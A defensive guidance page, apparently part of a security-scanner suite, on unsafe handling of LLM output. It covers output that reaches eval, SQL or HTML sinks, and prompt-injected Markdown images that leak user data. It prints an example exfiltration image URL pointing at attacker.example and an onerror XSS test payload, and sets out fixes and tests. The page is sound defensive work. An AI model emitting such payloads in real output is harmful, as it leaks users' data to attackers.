# output-handling (llm-output-to-sink, markdown-image-exfil)

As of: 2026-12-24. OWASP LLM05:2025 Improper Output Handling, LLM02:2025; Agentic ASI01:2026, ASI05:2026.

## What it is
Model output is attacker-influenced text. Treat it like a form field.
- **llm-output-to-sink (high/critical):** it reaches an interpreter or HTML: `eval`/`exec`, a shell, SQL, `pickle`/`yaml.load`, `render_template_string`, `Markup`, `mark_safe`, Streamlit `unsafe_allow_html=True`, React `dangerouslySetInnerHTML`, `innerHTML`, Vue `v-html`. Injected script runs in your user's session.
- **markdown-image-exfil (medium):** output is rendered as Markdown with images allowed (Streamlit `st.markdown`, `react-markdown`, `marked`, chat UIs). An injected `![](https://attacker.example/c?d=<the user's data>)` makes the user's browser send what the model saw to the attacker as soon as the message renders. No tool call, no click.

## Fix (change class: local)
- Render model output as text by default. If you render Markdown, sanitize it and drop images and links to hosts outside an allowlist:
```tsx
<ReactMarkdown disallowedElements={["img"]} urlTransform={(u) => (ALLOWED.test(u) ? u : "")}>{message.content}</ReactMarkdown>
```
```python
text = re.sub(r"!\[[^\]]*\]\([^)]*\)", "", reply)   # strip images before st.markdown
st.markdown(text)                                     # never unsafe_allow_html=True for model output
```
- Add a Content-Security-Policy with a strict `img-src` (`'self'` plus your CDN) so injected images can't load even if rendering slips. A CSP is defense in depth here, not the fix: it isn't read from code by any of the suite's scanners (web-app-hardening's surface lists security-header libraries, not policies), so `markdown-image-exfil` stays a trifecta leg until the renderer is fixed or a triage record with the CSP's `file:line` marks it mitigated.
- Parse structured output with a schema (JSON + validation), never `eval`/`pickle`; parameterize SQL; pass arguments as lists to subprocesses.
- HTML is the last resort: sanitize with DOMPurify (or `bleach`) with a minimal allowlist.

## Verify
Rerun SCAN. In a browser test, have a stubbed model return `<img src=x onerror=alert(1)>` and `![](https://attacker.example/x)`; assert no script runs and no request leaves.
